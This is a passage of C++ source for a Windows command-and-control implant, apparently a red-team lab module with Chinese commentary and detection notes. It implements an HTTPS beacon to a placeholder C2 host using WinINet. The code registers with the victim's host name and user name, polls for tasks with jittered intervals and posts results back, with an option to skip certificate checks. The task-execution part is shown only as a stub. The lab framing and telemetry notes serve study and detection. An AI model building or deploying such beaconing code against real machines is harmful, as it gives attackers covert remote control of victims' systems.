        // 发送后立即擦除头缓冲中的 Bearer 令牌副本；配置对象中的令牌在进程退出前仍然存在。
        SecureZeroMemory(&headers[0], headers.size());
        if (!sent) throw_wininet(ev, "HttpSendRequest", last);

        DWORD status = 0;
        DWORD status_len = sizeof(status);
        DWORD header_index = 0;
        if (!HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &status,
                            &status_len, &header_index)) {
            throw_wininet(ev, "HttpQueryInfo(status code)", GetLastError());
        }

        HttpResponse resp;
        resp.status = status;
        // 204 无响应体（D04 第 4.1 节）；其余状态循环读取直到无数据可读。
        if (status != 204) {
            std::vector<char> buf(65536);
            bool eof = false;
            while (!eof) {
                DWORD avail = 0;
                if (!InternetQueryDataAvailable(hRequest, &avail, 0, 0)) {
                    throw_wininet(ev, "InternetQueryDataAvailable", GetLastError());
                }
                if (avail == 0) break; // 文档语义：无更多数据（未到末尾时会等待）
                while (avail > 0) {
                    const DWORD want = std::min<DWORD>(avail, static_cast<DWORD>(buf.size()));
                    DWORD got = 0;
                    if (!InternetReadFile(hRequest, buf.data(), want, &got)) {
                        throw_wininet(ev, "InternetReadFile", GetLastError());
                    }
                    if (got == 0) { // 文档：成功且读到 0 字节表示到达末尾
                        eof = true;
                        break;
                    }
                    if (resp.body.size() + got > cfg_.max_frame) {
                        throw_err(3, "E_FRAME", tag + ".frame", "response body exceeds max_frame",
                                  "limit=" + std::to_string(cfg_.max_frame));
                    }
                    resp.body.append(buf.data(), got);
                    avail -= std::min(avail, got);
                }
            }
        }
        collect_tls_info(hRequest, resp); // 仅用于 DEBUG 日志；失败不影响流程
        resp.duration_ms = static_cast<unsigned long long>(GetTickCount64() - t0);
        resp.bytes_out = body.size();
        resp.bytes_in = resp.body.size();
        return resp;
    }

private:
    void close() {
        // 逆序关闭：请求句柄已由 HandleGuard 关闭，这里先连接句柄再根句柄。
        if (hConnect_) {
            InternetCloseHandle(hConnect_);
            hConnect_ = nullptr;
        }
        if (hInternet_) {
            InternetCloseHandle(hInternet_);
            hInternet_ = nullptr;
        }
    }

    void ensure(const std::string& ev) {
        if (hInternet_ && hConnect_) return;
        close();
        // INTERNET_OPEN_TYPE_PRECONFIG：沿用 WinINet/IE 代理配置（含 PAC）；回环地址默认绕过代理。
        // 隔离靶场若需强制直连，可把此参数改为 INTERNET_OPEN_TYPE_DIRECT。
        hInternet_ = InternetOpenA(cfg_.user_agent.c_str(), INTERNET_OPEN_TYPE_PRECONFIG, nullptr,
                                   nullptr, 0);
        if (!hInternet_) throw_wininet(ev, "InternetOpen", GetLastError());

        DWORD value = kConnectTimeoutMs;
        InternetSetOptionA(hInternet_, INTERNET_OPTION_CONNECT_TIMEOUT, &value, sizeof(value));
        value = kSendTimeoutMs;
        InternetSetOptionA(hInternet_, INTERNET_OPTION_SEND_TIMEOUT, &value, sizeof(value));
        value = kReceiveTimeoutMs;
        InternetSetOptionA(hInternet_, INTERNET_OPTION_RECEIVE_TIMEOUT, &value, sizeof(value));
        value = kConnectRetries;
        InternetSetOptionA(hInternet_, INTERNET_OPTION_CONNECT_RETRIES, &value, sizeof(value));

        // HTTPS 会话：服务类型 INTERNET_SERVICE_HTTP 加上 dwFlags=INTERNET_FLAG_SECURE；
        // 该连接下创建的请求句柄继承安全标志。dwService/dwFlags 的实际连接在 HttpSendRequest 时才建立。
        hConnect_ = InternetConnectA(hInternet_, cfg_.host.c_str(), static_cast<INTERNET_PORT>(cfg_.port),
                                     nullptr, nullptr, INTERNET_SERVICE_HTTP, INTERNET_FLAG_SECURE, 0);
        if (!hConnect_) {
            DWORD code = GetLastError();
            close();
            throw_wininet(ev, "InternetConnect", code);
        }
    }

    static void collect_tls_info(HINTERNET hRequest, HttpResponse& resp) {
        DWORD sec = 0;
        DWORD sec_len = sizeof(sec);
        if (InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &sec, &sec_len)) {
            resp.sec_flags = sec;
            resp.has_sec_flags = true;
        }
        PCCERT_CHAIN_CONTEXT chain = nullptr;
        DWORD chain_len = sizeof(chain);
        if (InternetQueryOptionA(hRequest, INTERNET_OPTION_SERVER_CERT_CHAIN_CONTEXT, &chain,
                                 &chain_len) && chain) {
            if (chain->cChain > 0 && chain->rgpChain && chain->rgpChain[0]->cElement > 0) {
                PCCERT_CONTEXT cert = chain->rgpChain[0]->rgpElement[0]->pCertContext;
                if (cert) {
                    char name[256] = {0};
                    DWORD n = CertGetNameStringA(cert, CERT_NAME_SIMPLE_DISPLAY_TYPE, 0, nullptr,
                                                 name, sizeof(name));
                    if (n > 1) resp.cert_subject.assign(name, n - 1);
                    unsigned char hash[32] = {0};
                    DWORD hash_len = sizeof(hash);
                    if (CertGetCertificateContextProperty(cert, CERT_SHA256_HASH_PROP_ID, hash,
                                                          &hash_len) && hash_len <= sizeof(hash)) {
                        static const char kHex[] = "0123456789abcdef";
                        const DWORD take = std::min<DWORD>(hash_len, 8);
                        for (DWORD i = 0; i < take; ++i) {
                            resp.cert_sha256_prefix.push_back(kHex[hash[i] >> 4]);
                            resp.cert_sha256_prefix.push_back(kHex[hash[i] & 0x0F]);
                        }
                    }
                }
            }
            CertFreeCertificateChain(chain);
        }
    }

    const Config& cfg_;
    HINTERNET hInternet_ = nullptr;
    HINTERNET hConnect_ = nullptr;
};
```
条件：用于已授权隔离靶场且 `<C2_HOST>:<C2_PORT>` 的 HTTPS 服务可达；默认严格校验证书，只有 `<INSECURE>=true` 才在 `HttpSendRequest` 前用 `INTERNET_OPTION_SECURITY_FLAGS` 关闭五类证书错误；`INTERNET_OPEN_TYPE_PRECONFIG` 可能使用系统代理。
检测/噪声：WinINet ETW `Microsoft-Windows-WinINet`、Sysmon 3/22、代理访问日志与 TLS 握手（SNI、证书、JA3/JA4）均可观测；严格模式对自签或 CN 不符返回 12045/12038/12037/12057 等并退出 3，`--insecure` 只影响本地校验，不改变握手内容；`InternetSetOption` 安全标志设置在发送前生效。

第 4 个单元实现 D03/D04 协议流程：构造 `/register` 独立 JSON 与 `/poll` beacon 信封，解析 task/ack/error 信封，回传 `/result` 的单分片 result 信封，并把校验失败映射到退出码 1–4。
```cpp
// ============================================================================
// 5. 协议：注册、beacon 轮询、任务信封解析、result 回传（D03 / D04）
// ============================================================================

struct SessionState {
    std::string sid;      // 注册后取得的 16 位小写十六进制会话 ID
    std::string last_tid; // 最近完成任务的 tid（beacon.data.ack_tid 可选字段）
    int last_rc = 0;      // 最近结果分类值 0–4
};

static bool is_lower_hex16(const std::string& s) {
    if (s.size() != 16) return false;
    for (unsigned char c : s) {
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    }
    return true;
}

// D02 第 5.2 节短码 → 退出码分类；未知或 E_OK 在错误信封中视为非法。
static int rc_for_short_code(const std::string& err) {
    if (err == "E_OK") return 0;
    if (err == "E_ARG" || err == "E_NOT_FOUND") return 1;
    if (err == "E_NET" || err == "E_TIMEOUT" || err == "E_RATE_LIMIT" || err == "E_INTERNAL") return 2;
    if (err == "E_VERIFY" || err == "E_FRAME" || err == "E_JSON" || err == "E_VERSION" ||
        err == "E_TYPE" || err == "E_FRAG") {
        return 3;
    }
    if (err == "E_PERM" || err == "E_AUTH") return 4;
    return -1;
}

static bool jint(const Json* v, long long& out) {
    if (!v || v->type != Json::Type::Number || !v->is_int) return false;
    out = v->i;
    return true;
}

static bool jstr(const Json* v, std::string& out) {
    if (!v || v->type != Json::Type::String) return false;
    out = v->s;
    return true;
}

static Json parse_json_object_body(const std::string& body, const char* event) {
    if (body.empty()) throw_err(3, "E_JSON", event, "empty JSON response body");
    if (body.size() >= 3 && static_cast<unsigned char>(body[0]) == 0xEF &&
        static_cast<unsigned char>(body[1]) == 0xBB && static_cast<unsigned char>(body[2]) == 0xBF) {
        throw_err(3, "E_JSON", event, "response body must not contain a UTF-8 BOM");
    }
    Json j;
    try {
        JsonParser parser(body);
        j = parser.parse_document();
    } catch (const JsonError& e) {
        throw_err(3, "E_JSON", event, "response JSON is invalid", e.what);
    }
    if (j.type != Json::Type::Object) {
        throw_err(3, "E_JSON", event, "response top-level value is not an object");
    }
    return j;
}

struct ErrorEnvelope {
    bool ok = false;
    int rc = 0;
    std::string err;
};

// 解析 D03 第 6 节的 error 信封：顶层 rc/err 必须同属一个分类，err 非 E_OK，data 为字符串。
static ErrorEnvelope parse_error_envelope(const std::string& body) {
    ErrorEnvelope out;
    if (body.empty()) return out;
    if (body.size() >= 3 && static_cast<unsigned char>(body[0]) == 0xEF &&
        static_cast<unsigned char>(body[1]) == 0xBB && static_cast<unsigned char>(body[2]) == 0xBF) {
        return out;
    }
    Json j;
    try {
        JsonParser parser(body);
        j = parser.parse_document();
    } catch (...) {
        return out;
    }
    if (j.type != Json::Type::Object) return out;
    long long v = 0;
    if (!jint(j.find("v"), v) || v != 1) return out;
    std::string type;
    if (!jstr(j.find("type"), type) || type != "error") return out;
    long long rc = 0;
    if (!jint(j.find("rc"), rc)) return out;
    std::string err;
    if (!jstr(j.find("err"), err)) return out;
    std::string data;
    if (!jstr(j.find("data"), data)) return out;
    int cls = rc_for_short_code(err);
    if (cls <= 0 || rc != cls) return out; // error 信封的 err 不得为 E_OK，rc 必须与短码分类一致
    out.ok = true;
    out.rc = cls;
    out.err = err;
    return out;
}

// 非成功状态：优先按 error 信封的 err/rc 分支，HTTP 状态码作兜底（D02 第 5.2 节单一映射）。
[[noreturn]] static void throw_http_error(DWORD status, const std::string& body,
                                          const std::string& event) {
    ErrorEnvelope ee = parse_error_envelope(body);
    AppError e;
    e.event = event;
    if (ee.ok) {
        e.rc = ee.rc;
        e.err = ee.err;
        e.msg = "server returned error envelope";
        e.detail = "HTTP " + std::to_string(status);
        e.transient = (e.rc == 2);
        throw e;
    }
    switch (status) {
        case 200:
            e.rc = 3;
            e.err = "E_VERIFY";
            e.msg = "malformed error envelope in HTTP 200 response";
            break;
        case 400:
            e.rc = 1;
            e.err = "E_ARG";
            e.msg = "HTTP 400 without parseable error envelope";
            break;
        case 401:
            e.rc = 4;
            e.err = "E_AUTH";
            e.msg = "HTTP 401 without parseable error envelope";
            break;
        case 404:
            e.rc = 1;
            e.err = "E_NOT_FOUND";
            e.msg = "HTTP 404 without parseable error envelope";
            break;
        case 409:
            e.rc = 3;
            e.err = "E_FRAG";
            e.msg = "HTTP 409 without parseable error envelope";
            break;
        case 413:
            e.rc = 3;
            e.err = "E_FRAME";
            e.msg = "HTTP 413 without parseable error envelope";
            break;
        case 429:
            e.rc = 2;
            e.err = "E_RATE_LIMIT";
            e.msg = "HTTP 429 without parseable error envelope";
            break;
        case 503:
            e.rc = 2;
            e.err = "E_INTERNAL";
            e.msg = "HTTP 503 without parseable error envelope";
            break;
        default:
            e.rc = 2;
            e.err = "E_NET";
            e.msg = "unexpected HTTP status (redirects are not followed)";
            break;
    }
    e.detail = "HTTP " + std::to_string(status);
    e.transient = (e.rc == 2);
    throw e;
}

static void log_tls_debug(const HttpResponse& resp, const std::string& sid, const std::string& tid,
                          const char* event) {
    if (g_log_level > LOG_DEBUG) return;
    std::string m = "tls";
    if (resp.has_sec_flags) {
        m += " secure=";
        m += ((resp.sec_flags & SECURITY_FLAG_SECURE) != 0) ? "1" : "0";
    }
    if (!resp.cert_subject.empty()) {
        m += " subject=";
        m += utf8_clean(resp.cert_subject, 100);
    }
    if (!resp.cert_sha256_prefix.empty()) {
        m += " sha256_prefix=";
        m += resp.cert_sha256_prefix;
    }
    log_json(make_log("DEBUG", event, sid, tid, 0, m));
}
```
条件：随同一单文件编译；协议辅助只处理内存中的 JSON、短码与错误信封，不主动建立网络连接；输入响应体须已通过大小上限校验。
检测/噪声：本子块无独立系统行为；纯内存字符串解析与状态映射，不产生文件、注册表、进程或网络事件。

续第 4 个单元：注册链路（`/register`）的本地身份派生、请求体构造与响应解析（D04 第 3 节）。
```cpp

// ---- 注册（D04 第 3 节：独立 JSON 对象，不是信封） ----

static std::string utf8_from_wide(const wchar_t* w) {
    if (!w || !*w) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 1) return std::string();
    std::string out(static_cast<size_t>(n - 1), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w, -1, &out[0], n, nullptr, nullptr);
    return out;
}

static std::string local_hostname() {
    wchar_t buf[256] = {0};
    DWORD sz = static_cast<DWORD>(sizeof(buf) / sizeof(buf[0]));
    std::string s;
    if (GetComputerNameExW(ComputerNameDnsHostname, buf, &sz)) s = utf8_from_wide(buf);
    if (s.empty()) {
        if (const char* e = env_nonempty("COMPUTERNAME")) s = e;
    }
    if (s.empty()) s = "lab-win";
    s = utf8_clean(s, 200);
    s = utf8_truncate(s, 255);
    return s.empty() ? std::string("lab-win") : s;
}

static std::string local_username() {
    wchar_t buf[256] = {0};
    DWORD sz = static_cast<DWORD>(sizeof(buf) / sizeof(buf[0]));
    std::string s;
    if (GetUserNameW(buf, &sz)) s = utf8_from_wide(buf);
    if (s.empty()) {
        if (const char* e = env_nonempty("USERNAME")) s = e;
    }
    if (s.empty()) s = "labuser";
    s = utf8_clean(s, 100);
    s = utf8_truncate(s, 128);
    return s.empty() ? std::string("labuser") : s;
}

static std::string derived_implant_id(const std::string& hostname) {
    // D04：implant_id 1–64 字符 [A-Za-z0-9._-]；这里由主机名派生稳定标识，同一主机重复注册复用 sid。
    std::string id = "imp-";
    for (unsigned char c : hostname) {
        if (id.size() >= 64) break;
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '-';
        id.push_back(ok ? static_cast<char>(c) : '-');
    }
    if (id.size() > 64) id.resize(64);
    if (id == "imp-") id += "lab";
    return id;
}

static const char* arch_string() {
#if defined(_M_X64) || defined(__x86_64__)
    return "x64";
#elif defined(_M_ARM64) || defined(__aarch64__)
    return "arm64";
#elif defined(_M_IX86) || defined(__i386__)
    return "x86";
#else
    return "x64";
#endif
}

static std::string make_register_body(const Config& cfg) {
    const std::string hostname = local_hostname();
    const std::string username = local_username();
    const std::string implant_id = derived_implant_id(hostname);
    std::string body;
    body += "{\"v\":1,\"implant_id\":\"" + json_escape(implant_id) + "\"";
    body += ",\"hostname\":\"" + json_escape(hostname) + "\"";
    body += ",\"username\":\"" + json_escape(username) + "\"";
    body += ",\"os\":\"windows\",\"arch\":\"";
    body += arch_string();
    body += "\",\"pid\":" + std::to_string(static_cast<unsigned long>(GetCurrentProcessId()));
    body += ",\"interval\":" + std::to_string(cfg.beacon_interval);
    body += ",\"jitter\":" + std::to_string(cfg.jitter);
    body += "}";
    return body;
}

struct RegisterResult {
    std::string sid;
    long long interval = 0;
    long long jitter = 0;
    long long max_frame = 0;
    long long lease_seconds = 0;
};

static RegisterResult parse_register_response(const std::string& body, const char* event) {
    Json j = parse_json_object_body(body, event);
    long long v = 0;
    if (!jint(j.find("v"), v) || v != 1) {
        throw_err(3, "E_VERSION", event, "register response v must be integer 1");
    }
    RegisterResult r;
    if (!jstr(j.find("sid"), r.sid) || !is_lower_hex16(r.sid)) {
        throw_err(3, "E_VERIFY", event, "register response sid must be 16 lowercase hex chars");
    }
    if (!jint(j.find("interval"), r.interval) || r.interval < 1 || r.interval > 86400) {
        throw_err(3, "E_VERIFY", event, "register response interval out of range");
    }
    if (!jint(j.find("jitter"), r.jitter) || r.jitter < 0 || r.jitter > 90) {
        throw_err(3, "E_VERIFY", event, "register response jitter out of range");
    }
    if (!jint(j.find("max_frame"), r.max_frame) || r.max_frame < 1024 || r.max_frame > 4194304) {
        throw_err(3, "E_VERIFY", event, "register response max_frame out of range");
    }
    if (!jint(j.find("lease_seconds"), r.lease_seconds) || r.lease_seconds < 1 ||
        r.lease_seconds > 3600) {
        throw_err(3, "E_VERIFY", event, "register response lease_seconds out of range");
    }
    long long server_ts = 0;
    if (!jint(j.find("server_ts"), server_ts) || server_ts < 0) {
        throw_err(3, "E_VERIFY", event, "register response server_ts is invalid");
    }
    return r;
}

static void do_register(WinInetSession& session, Config& cfg, SessionState& state) {
    const std::string body = make_register_body(cfg);
    const HttpResponse resp = session.post("/register", body, "register");
    if (resp.status != 200) throw_http_error(resp.status, resp.body, "register.resp");
    if (parse_error_envelope(resp.body).ok) throw_http_error(resp.status, resp.body, "register.resp");
    const RegisterResult rr = parse_register_response(resp.body, "register.resp");

    // 采用服务端返回的生效参数（D04 第 3.1/3.2 节）；后续轮询按同值执行。
    cfg.beacon_interval = static_cast<unsigned int>(rr.interval);
    cfg.jitter = static_cast<int>(rr.jitter);
    cfg.max_frame = static_cast<unsigned int>(rr.max_frame);
    state.sid = rr.sid;

    LogFields lf = make_log("INFO", "register.ok", state.sid, "", 0, "registered with server");
    lf.has_bytes = true;
    lf.bytes = body.size();
    lf.has_duration = true;
    lf.duration_ms = static_cast<long long>(resp.duration_ms);
    log_json(lf);
    log_tls_debug(resp, state.sid, "", "tls.cert");
}
```
条件：随同一单文件编译；注册辅助只在内存中读取本机主机名/用户名并构造请求体，不执行外部命令；响应须为 200 独立注册 JSON，字段不符归 `E_VERIFY`/`E_ARG`。
检测/噪声：本子块无独立系统行为；主机名/用户名读取为本地查询，不产生网络流量、文件写入或注册表变更。

续第 4 个单元：轮询链路（`/poll`）的 beacon 信封构造、task 信封解析与 204/200 分支（D04 第 4 节）。
```cpp

// ---- 轮询（D04 第 4 节：/poll 携带 beacon 信封；204 无任务；200 为 task 信封） ----

static std::string make_beacon_body(const SessionState& state) {
    MEMORYSTATUSEX mem;
    ZeroMemory(&mem, sizeof(mem));
    mem.dwLength = sizeof(mem);
    unsigned long load = 0;
    if (GlobalMemoryStatusEx(&mem)) load = mem.dwMemoryLoad; // 0–100，仅作 beacon.data.load 状态
    std::string body;
    body += "{\"v\":1,\"type\":\"beacon\",\"sid\":\"" + state.sid + "\"";
    body += ",\"tid\":\"\",\"seq\":0,\"total\":1,\"enc\":\"json\",\"ts\":";
    body += std::to_string(now_unix_ms());
    body += ",\"data\":{\"status\":\"idle\",\"load\":" + std::to_string(load);
    body += ",\"last_rc\":" + std::to_string(state.last_rc);
    if (!state.last_tid.empty()) body += ",\"ack_tid\":\"" + state.last_tid + "\"";
    body += "}}";
    return body;
}

struct TaskInfo {
    std::string tid;
    std::string command;
    std::string args_json = "[]";
    int timeout_s = 30;
};

static TaskInfo parse_task_envelope(const std::string& body, const std::string& expected_sid,
                                    const char* event) {
    Json j = parse_json_object_body(body, event);
    long long v = 0;
    if (!jint(j.find("v"), v) || v != 1) {
        throw_err(3, "E_VERSION", event, "task envelope v must be integer 1");
    }
    std::string type;
    if (!jstr(j.find("type"), type)) throw_err(3, "E_TYPE", event, "task envelope type is missing");
    if (type == "error") throw_http_error(200, body, event);
    if (type != "task") throw_err(3, "E_TYPE", event, "response is not a task envelope");

    std::string sid;
    if (!jstr(j.find("sid"), sid) || !is_lower_hex16(sid)) {
        throw_err(1, "E_ARG", event, "task envelope sid has invalid format");
    }
    if (sid != expected_sid) {
        throw_err(3, "E_VERIFY", event, "task envelope sid does not match the registered session");
    }

    TaskInfo t;
    if (!jstr(j.find("tid"), t.tid) || !is_lower_hex16(t.tid)) {
        throw_err(1, "E_ARG", event, "task envelope tid has invalid format");
    }
    long long seq = 0;
    long long total = 0;
    if (!jint(j.find("seq"), seq) || !jint(j.find("total"), total)) {
        throw_err(3, "E_FRAG", event, "task envelope seq/total must be integers");
    }
    if (seq != 0 || total != 1) {
        throw_err(3, "E_FRAG", event, "multi-fragment task is not supported by this v1 transport card");
    }
    std::string enc;
    if (!jstr(j.find("enc"), enc)) throw_err(1, "E_ARG", event, "task envelope enc is missing");
    if (enc != "json") throw_err(1, "E_ARG", event, "task envelope enc must be json in v1");
    long long ts = 0;
    if (!jint(j.find("ts"), ts) || ts < 0) throw_err(1, "E_ARG", event, "task envelope ts is invalid");

    const Json* data = j.find("data");
    if (!data || data->type != Json::Type::Object) {
        throw_err(1, "E_ARG", event, "task envelope data must be an object");
    }
    std::string cmd;
    if (!jstr(data->find("command"), cmd) || cmd.empty() || cmd.size() > 128) {
        throw_err(1, "E_ARG", event, "task command must be 1-128 chars");
    }
    t.command = cmd;
    if (const Json* args = data->find("args")) {
        if (args->type != Json::Type::Array) throw_err(1, "E_ARG", event, "task args must be an array");
        if (args->a.size() > 32) throw_err(1, "E_ARG", event, "task args has more than 32 items");
        for (const Json& item : args->a) {
            if (item.type != Json::Type::String) {
                throw_err(1, "E_ARG", event, "task args items must be strings");
            }
            if (item.s.size() > 512) throw_err(1, "E_ARG", event, "task args item exceeds 512 bytes");
        }
        t.args_json = json_compact(*args);
    }
    if (const Json* timeout = data->find("timeout_s")) {
        long long x = 0;
        if (!jint(timeout, x) || x < 1 || x > 3600) {
            throw_err(1, "E_ARG", event, "task timeout_s must be an integer in 1-3600");
        }
        t.timeout_s = static_cast<int>(x);
    }
    return t;
}

static bool do_poll(WinInetSession& session, const Config& cfg, SessionState& state, TaskInfo& task) {
    (void)cfg;
    const std::string body = make_beacon_body(state);
    const HttpResponse resp = session.post("/poll", body, "poll");

    LogFields sent = make_log("INFO", "beacon.sent", state.sid, "", 0, "beacon envelope sent");
    sent.has_bytes = true;
    sent.bytes = body.size();
    sent.has_duration = true;
    sent.duration_ms = static_cast<long long>(resp.duration_ms);
    log_json(sent);

    if (resp.status == 204) {
        LogFields lf = make_log("INFO", "poll.empty", state.sid, "", 0, "no task available (204)");
        lf.has_bytes = true;
        lf.bytes = 0;
        lf.has_duration = true;
        lf.duration_ms = static_cast<long long>(resp.duration_ms);
        log_json(lf);
        log_tls_debug(resp, state.sid, "", "tls.cert");
        return false;
    }
    if (resp.status != 200) throw_http_error(resp.status, resp.body, "poll.resp");
    if (parse_error_envelope(resp.body).ok) throw_http_error(resp.status, resp.body, "poll.resp");
    task = parse_task_envelope(resp.body, state.sid, "poll.resp");

    LogFields lf = make_log("INFO", "task.recv", state.sid, task.tid, 0, "task envelope received");
    lf.has_bytes = true;
    lf.bytes = resp.bytes_in;
    lf.has_duration = true;
    lf.duration_ms = static_cast<long long>(resp.duration_ms);
    log_json(lf);
    log_tls_debug(resp, state.sid, task.tid, "tls.cert");
    return true;
}
```
条件：随同一单文件编译；轮询辅助只构造与解析内存 JSON，`GlobalMemoryStatusEx` 仅读取本进程负载；task 信封要求 `sid` 匹配当前会话、`seq=0`、`total=1`、`enc=json`。
检测/噪声：本子块无独立系统行为；只读内存与系统负载查询，不主动发起网络请求，不写文件或注册表。

续第 4 个单元：结果回传链路（`/result`）的 result 信封构造与 ack/error 响应解析（D04 第 6 节）。
```cpp

// ---- 结果（D04 第 6 节：/result 携带 result 信封；单分片成功应返回 200 + ack 信封） ----

static std::string make_result_body(const SessionState& state, const TaskInfo& task) {
    // 本卡只验证传输与信封往返，不执行任务；真实执行由任务模块卡替换 data 与 rc/err。
    std::string data = "{\"command\":\"" + json_escape(task.command) + "\"";
    data += ",\"args\":" + task.args_json;
    data += ",\"transport\":\"wininet-stub\",\"executed\":false}";
    std::string body = "{\"v\":1,\"type\":\"result\",\"sid\":\"" + state.sid + "\"";
    body += ",\"tid\":\"" + task.tid + "\",\"seq\":0,\"total\":1,\"enc\":\"json\",\"ts\":";
    body += std::to_string(now_unix_ms());
    body += ",\"rc\":0,\"err\":\"E_OK\",\"data\":" + data + "}";
    return body;
}

struct AckInfo {
    std::string task_state; // completed 或 failed
};

static AckInfo parse_ack_envelope(const std::string& body, DWORD status, const std::string& expected_sid,
                                  const std::string& expected_tid, const char* event) {
    Json j = parse_json_object_body(body, event);
    long long v = 0;
    if (!jint(j.find("v"), v) || v != 1) {
        throw_err(3, "E_VERSION", event, "ack envelope v must be integer 1");
    }
    std::string type;
    if (!jstr(j.find("type"), type)) throw_err(3, "E_TYPE", event, "ack envelope type is missing");
    if (type == "error") throw_http_error(status, body, event);
    if (type != "ack") throw_err(3, "E_TYPE", event, "response is not an ack envelope");

    std::string sid;
    if (!jstr(j.find("sid"), sid) || !is_lower_hex16(sid)) {
        throw_err(1, "E_ARG", event, "ack envelope sid has invalid format");
    }
    if (sid != expected_sid) {
        throw_err(3, "E_VERIFY", event, "ack envelope sid does not match the registered session");
    }
    std::string tid;
    if (!jstr(j.find("tid"), tid) || !is_lower_hex16(tid)) {
        throw_err(1, "E_ARG", event, "ack envelope tid has invalid format");
    }
    if (tid != expected_tid) {
        throw_err(3, "E_VERIFY", event, "ack envelope tid does not match the submitted task");
    }
    long long seq = 0;
    long long total = 0;
    if (!jint(j.find("seq"), seq) || !jint(j.find("total"), total) || seq != 0 || total != 1) {
        throw_err(3, "E_FRAG", event, "ack envelope seq/total must be 0/1");
    }
    std::string enc;
    if (!jstr(j.find("enc"), enc)) throw_err(1, "E_ARG", event, "ack envelope enc is missing");
    if (enc != "json") throw_err(1, "E_ARG", event, "ack envelope enc must be json");
    long long ts = 0;
    if (!jint(j.find("ts"), ts) || ts < 0) throw_err(1, "E_ARG", event, "ack envelope ts is invalid");

    if (status != 200) {
        // 本卡只发送 total=1 的 result；D04 规定单分片在一次请求内完成并回 200，202 仅用于多分片未收齐。
        throw_err(3, "E_VERIFY", event, "unexpected non-200 ack for single-fragment result",
                  "HTTP " + std::to_string(status));
    }
    const Json* data = j.find("data");
    if (!data || data->type != Json::Type::Object) {
        throw_err(3, "E_VERIFY", event, "ack envelope data must be an object");
    }
    const Json* received = data->find("received");
    if (!received || received->type != Json::Type::Bool || !received->b) {
        throw_err(3, "E_VERIFY", event, "ack.data.received must be true");
    }
    AckInfo ack;
    if (!jstr(data->find("task_state"), ack.task_state)) {
        throw_err(3, "E_VERIFY", event, "ack.data.task_state is missing");
    }
    if (ack.task_state != "completed" && ack.task_state != "failed") {
        throw_err(3, "E_VERIFY", event, "ack.data.task_state has unexpected value");
    }
    return ack;
}

static void do_result(WinInetSession& session, const Config& cfg, SessionState& state,
                      const TaskInfo& task) {
    try {
        const std::string body = make_result_body(state, task);
        if (body.size() > cfg.max_frame) {
            throw_err(3, "E_FRAME", "result.local", "result envelope exceeds max_frame",
                      "bytes=" + std::to_string(body.size()));
        }
        const HttpResponse resp = session.post("/result", body, "result");

        LogFields sent = make_log("INFO", "result.sent", state.sid, task.tid, 0, "result envelope sent");
        sent.has_bytes = true;
        sent.bytes = body.size();
        sent.has_duration = true;
        sent.duration_ms = static_cast<long long>(resp.duration_ms);
        log_json(sent);

        if (resp.status != 200 && resp.status != 202) {
            throw_http_error(resp.status, resp.body, "result.resp");
        }
        if (parse_error_envelope(resp.body).ok) {
            throw_http_error(resp.status, resp.body, "result.resp");
        }
        const AckInfo ack = parse_ack_envelope(resp.body, resp.status, state.sid, task.tid, "result.resp");
        state.last_tid = task.tid;
        state.last_rc = 0;

        LogFields lf = make_log("INFO", "result.ack", state.sid, task.tid, 0,
                                "result acknowledged: " + ack.task_state);
        lf.has_bytes = true;
        lf.bytes = resp.bytes_in;
        lf.has_duration = true;
        lf.duration_ms = static_cast<long long>(resp.duration_ms);
        log_json(lf);
        log_tls_debug(resp, state.sid, task.tid, "tls.cert");
    } catch (const AppError& e) {
        AppError copy = e;
        if (copy.tid.empty()) copy.tid = task.tid;
        throw copy;
    }
}
```
条件：服务端按 D04 提供 `<URI>/register`、`/poll`、`/result` 并接受 `Authorization: Bearer <AUTH_TOKEN>`；`/poll` 的 `204` 视为无任务，`200` 仅处理单分片 `task`（`seq=0,total=1,enc=json`）；`/result` 只发送单分片 `result` 并期待 `200` ack；多分片任务与 `202` ack 在本卡按 `E_FRAG`/`E_VERIFY` 拒绝。
检测/噪声：网络侧表现为一次性 `POST <URI>/register`、按周期重复的 `POST <URI>/poll`、收到任务后的 `POST <URI>/result`；请求头固定 `Content-Type: application/json;charset=utf-8`、`Accept: application/json`、`Authorization: Bearer`，UA 为 `<USER_AGENT>`；信封为紧凑 JSON，日志只记长度与 ID，不输出令牌或正文。

第 5 个单元是入口与主循环：注册、轮询、回传结果，按 `interval ± jitter%` 可中断休眠；瞬时错误（退出码 2）在循环模式重置会话并按 1→2→…→30 秒退避重试，`--once` 完成一次循环后退出。
```cpp
// ============================================================================
// 6. 主循环：注册 → 轮询 → 收到 task 时回传 result → interval ± jitter 休眠
// ============================================================================

static volatile LONG g_stop = 0;

static BOOL WINAPI console_ctrl_handler(DWORD type) {
    if (type == CTRL_C_EVENT || type == CTRL_BREAK_EVENT || type == CTRL_CLOSE_EVENT ||
        type == CTRL_SHUTDOWN_EVENT) {
        InterlockedExchange(&g_stop, 1);
        return TRUE;
    }
    return FALSE;
}

static bool stop_requested() {
    return InterlockedCompareExchange(&g_stop, 0, 0) != 0;
}

// 分片休眠，Ctrl+C 后最多 100 ms 退出；不在休眠中发起网络请求。
static void interruptible_sleep_ms(unsigned long long total_ms) {
    const unsigned long long kStepMs = 100;
    unsigned long long left = total_ms;
    while (left > 0 && !stop_requested()) {
        const unsigned long long step = std::min(left, kStepMs);
        std::this_thread::sleep_for(std::chrono::milliseconds(step));
        left -= step;
    }
}

// D02：实际间隔 = interval × (1 ± jitter/100)；jitter=0 时为固定周期，下限 10%。
static unsigned long long compute_sleep_ms(const Config& cfg, std::mt19937_64& rng) {
    const double base = static_cast<double>(cfg.beacon_interval) * 1000.0;
    if (cfg.jitter <= 0) return static_cast<unsigned long long>(base);
    std::uniform_real_distribution<double> dist(-static_cast<double>(cfg.jitter),
                                                static_cast<double>(cfg.jitter));
    double ms = base * (1.0 + dist(rng) / 100.0);
    if (ms < 100.0) ms = 100.0;
    return static_cast<unsigned long long>(ms);
}

static int run_beacon(Config& cfg, WinInetSession& session) {
    SessionState state;
    std::random_device rd;
    std::seed_seq seq{rd(), rd(), static_cast<unsigned>(GetTickCount64()),
